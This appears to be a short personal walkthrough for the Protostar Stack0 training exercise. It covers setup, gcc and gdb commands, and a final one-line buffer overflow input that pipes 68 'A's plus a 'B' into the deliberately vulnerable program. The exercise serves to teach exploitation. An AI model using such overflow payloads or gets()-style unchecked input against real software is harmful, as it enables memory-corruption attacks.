# [Protostar Stack0](https://exploit.education/protostar/stack-zero/)

## Pre-condition
- I'm using macos M1 pro version 27.2.1
- Install Kali linux (you can you virtual machine)
- Install gcc and gdb
## Steps
- Create stack0.c file contains the same data as https://exploit.education/protostar/stack-zero/
- Add following line before main function to ensure gcc can combine it
  ```
  char *gets(char *s); // Add this line so GCC recognizes gets()'
  ```
- Run following commands to debug and understand the code
  ```
  - gcc -g -o stack0 stack0.c
  - gdb ./stack0
  - disassemble main
  ```
- (python -c "print('A'*68 + 'B')") | ./stack0
